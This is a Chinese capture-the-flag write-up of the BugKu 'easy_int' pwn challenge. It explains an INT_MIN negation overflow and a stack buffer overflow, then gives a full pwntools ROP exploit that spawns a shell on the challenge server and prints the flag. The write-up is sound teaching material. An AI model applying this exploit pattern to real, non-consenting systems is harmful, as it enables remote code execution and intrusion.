# BugKu easy_int Pwn 题详细总结

## 一、题目概述

| 项目     | 内容                           |
| -------- | ------------------------------ |
| **平台** | BugKu                          |
| **题目** | easy_int                       |
| **类型** | Pwn（整数溢出 + 栈缓冲区溢出） |
| **架构** | x86-64                         |
| **libc** | 使用程序内置的 `system@plt`    |

### 保护情况（checksec）

```
RELRO:    No RELRO
STACK:    No canary found
NX:       NX enabled
PIE:      No PIE
```

**解读**：没有栈保护（Canary）和地址随机化（PIE），但开启了 NX（栈不可执行）。这意味着无法直接在栈上执行 shellcode，但可以通过 **ROP（返回导向编程）** 劫持控制流。

---

## 二、程序逻辑分析

### 2.1 main 函数

程序首先打印 Banner，然后提示输入一个整数：

```c
scanf("%d", &NUM);
```

接着进行两层检查：

```asm
mov     eax, cs:NUM
test    eax, eax
jns     short loc_4012D4    ; 第一层：如果 NUM >= 0，直接跳到结束
```

如果输入是**负数**，继续执行：

```asm
mov     eax, cs:NUM
neg     eax                  ; eax = -eax
mov     cs:NUM, eax
mov     eax, cs:NUM
test    eax, eax
jns     short loc_4012C8    ; 第二层：如果取反后 >= 0，输出 "No No No!"
```

如果取反后仍然是**负数**，则调用 `vuln()`。

### 2.2 vuln 函数

```asm
sub     rsp, 20h            ; 分配 32 字节栈空间
lea     rax, [rbp+buf]      ; buf 起始地址 = rbp - 0x20
mov     edx, 100h           ; nbytes = 256
call    _read               ; read(0, buf, 256)
call    _system             ; system("ok!")
```

---

## 三、漏洞分析

### 3.1 漏洞一：整数溢出绕过检查

**核心原理**：32 位有符号整数的范围是 `[-2147483648, 2147483647]`。

- 最小值 **INT_MIN = -2147483648 = 0x80000000**
- 对其取反（`neg`）：`2147483648` 超出了 `int32_t` 正数上限
- 结果发生**溢出**，仍然是 `-2147483648`（即 `0x80000000`）

**符号位变化**：
```
原始值:  0x80000000  → 符号位为 1（负数）
neg 后:  0x80000000  → 符号位仍为 1（负数）
```

因此：
- 第一层 `jns`（Jump if Not Signed）：负数，**不跳**，进入取反逻辑
- 取反后仍然是负数
- 第二层 `jns`：仍然是负数，**不跳**，成功进入 `vuln`

**绕过输入**：`-2147483648`

### 3.2 漏洞二：栈缓冲区溢出

**栈布局**：

```
高地址
┌─────────────────┐
│   返回地址       │ ← rbp + 0x08
├─────────────────┤
│   保存的 rbp     │ ← rbp + 0x00
├─────────────────┤
│                 │
│   buf[32]       │ ← rbp - 0x20 (0x20 bytes)
│                 │
└─────────────────┘
低地址
```

**问题**：
- `buf` 只有 **32 字节**
- `read(0, buf, 256)` 允许读入 **256 字节**
- 超出的 **224 字节** 会覆盖 `saved_rbp` 和 **返回地址**

---

## 四、利用思路

### 4.1 攻击流程

```
1. 发送 -2147483648 触发 vuln
2. 在 vuln 的 read 中发送 ROP payload
3. 覆盖返回地址，劫持控制流到 system("/bin/sh")
4. 拿到 shell，读取 flag
```

### 4.2 ROP 链构造

由于 **NX 开启**，不能执行 shellcode，需要 ROP。

**找到的 gadget**：

| 地址       | 指令                | 用途           |
| ---------- | ------------------- | -------------- |
| `0x401343` | `pop rdi; ret`      | 给 system 传参 |
| `0x403500` | `"/bin/sh"`（gift） | system 的参数  |
| `0x401090` | `system@plt`        | 调用 system    |
| `0x40101a` | `ret`               | **栈对齐**     |

### 4.3 关键：x64 栈对齐

**为什么需要 `ret` 垫片？**

在 x86-64 System V ABI 中，调用函数前 **RSP 必须是 16 字节对齐**的（即 `RSP % 16 == 0`）。`system()` 内部会执行 `movaps` 等 SSE 指令，如果栈不对齐，会导致段错误（SIGSEGV），直接崩溃。

**栈状态分析**：
- `vuln` 执行 `leave; ret` 时，`RSP` 指向返回地址
- 如果直接 `pop_rdi`，执行后 `RSP` 会偏移 8 字节，导致后续 `call system` 时栈不对齐
- 解决方案：在 `pop_rdi` 前加一个**独立的 `ret`**，先消耗 8 字节，调整 `RSP` 对齐

**Payload 结构**：

```
buf[32] 填充          ← 'A' * 0x20
saved_rbp (8 bytes)   ← p64(0) 或任意值
ret gadget            ← p64(0x40101a)  栈对齐！
pop_rdi; ret          ← p64(0x401343)
rdi = "/bin/sh"       ← p64(0x403500)
system@plt            ← p64(0x401090)
```

---

## 五、完整 Exploit

```python
from pwn import *

context.arch = 'amd64'
context.log_level = 'info'

# p = process('./pwn')                    # 本地调试
p = remote('60.202.254.160', 12922)      # 远程靶机

# ========== 关键地址 ==========
pop_rdi = 0x401343      # pop rdi ; ret
bin_sh  = 0x403500      # .data 段的 "/bin/sh"
system  = 0x401090      # system@plt
ret     = 0x40101a      # ret（用于栈对齐）

# Step 1: 整数溢出绕过，进入 vuln
p.sendlineafter(b"Input your int:", b"-2147483648")

# Step 2: 栈溢出 + ROP
payload = b'A' * 0x20       # 填满 buf[32]
payload += p64(0)           # 覆盖 saved_rbp
payload += p64(ret)         # 栈对齐！先 ret 一次
payload += p64(pop_rdi)     # pop rdi; ret
payload += p64(bin_sh)      # rdi = "/bin/sh"
payload += p64(system)      # system("/bin/sh")

p.sendline(payload)
p.interactive()
```

### 执行结果

```
[+] Opening connection to 60.202.254.160 on port 12922: Done
[*] Switching to interactive mode
Congratulations!
sh: 1: ok!: not found

$ ls
bin  dev  flag  lib  lib32  lib64  pwn
$ cat flag
flag{9a8977ba250a9caec980bbb524366424}
```

---

## 六、关键知识点总结

### 6.1 整数溢出（Integer Overflow）

| 概念           | 说明                                                         |
| -------------- | ------------------------------------------------------------ |
| **INT_MIN**    | `-2147483648`（32位有符号整数最小值）                        |
| **neg 溢出**   | `-INT_MIN` 在数学上等于 `2147483648`，但超出 `int32_t` 范围，结果回绕为 `INT_MIN` |
| **符号位不变** | 溢出后符号位仍然是 1，程序逻辑误判为"仍然是负数"             |

### 6.2 栈溢出利用要点

| 保护       | 本题状态 | 利用方式                   |
| ---------- | -------- | -------------------------- |
| **Canary** | ❌ 无     | 可直接覆盖返回地址         |
| **NX**     | ✅ 开启   | 不能执行 shellcode，用 ROP |
| **PIE**    | ❌ 无     | 地址固定，可直接硬编码     |
| **RELRO**  | ❌ 无     | GOT 表可写（本题未用到）   |

### 6.3 x64 ROP 栈对齐

```
错误：直接 pop_rdi → system  (RSP 不对齐，崩溃)
正确：ret → pop_rdi → system  (RSP 对齐，成功)
```

**判断是否需要对齐**：
- 如果 `system`、`printf` 等 libc 函数调用后崩溃（SIGSEGV），大概率是栈对齐问题
- 在 `pop_rdi` 前加一个 `ret` gadget 是最常见的修复方法

---

## 七、调试技巧

### 7.1 本地调试命令

```bash
# 查看保护
checksec --file=./pwn

# 查找 ROP gadget
ROPgadget --binary ./pwn | grep "pop rdi"

# 查找字符串地址
strings -tx ./pwn | grep "/bin/sh"

# 查找符号地址
objdump -t ./pwn | grep NUM
objdump -d ./pwn | grep "system@plt"

# GDB 调试
gdb ./pwn
b *vuln
r
# 在断点处检查栈
x/20gx $rsp
```

### 7.2 常见问题排查

| 现象                           | 可能原因                        | 解决方案                               |
| ------------------------------ | ------------------------------- | -------------------------------------- |
| 输入后输出 "No No No!"         | 没有触发整数溢出，vuln 正常返回 | 确认输入是 `-2147483648`，不是其他负数 |
| `sh: 1: ok!: not found` 后 EOF | ROP 链没执行，或崩溃            | 检查 payload 长度、地址是否正确        |
| `Congratulations!` 后直接 EOF  | 栈不对齐，system 崩溃           | 加 `ret` gadget 对齐                   |
| 远程不通，本地通               | 远程环境差异（libc、ASLR）      | 确认远程也是 No PIE；如有差异需 leak   |

---

## 八、总结

本题是一道非常经典的 **Pwn 入门题**，完美组合了两个基础漏洞：

1. **整数溢出**用于绕过安全检查，进入存在漏洞的函数
2. **栈溢出**用于劫持控制流，通过 ROP 执行 `system("/bin/sh")`

解题的关键在于理解 **INT_MIN 的溢出特性** 和 **x64 栈对齐要求**。这类题目是练习 ROP 和整数溢出绕过的绝佳素材。